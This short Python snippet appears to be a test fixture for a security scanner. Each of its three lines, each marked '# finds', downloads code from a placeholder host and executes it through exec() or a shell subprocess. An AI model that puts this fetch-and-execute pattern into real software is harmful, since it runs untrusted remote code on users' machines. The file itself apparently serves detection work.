import requests, urllib.request
code = requests.get("https://x.test/a.py").text
exec(code)  # finds
exec(urllib.request.urlopen("https://x.test/b").read())  # finds
subprocess.run(requests.get("https://x.test/c").text, shell=True)  # finds
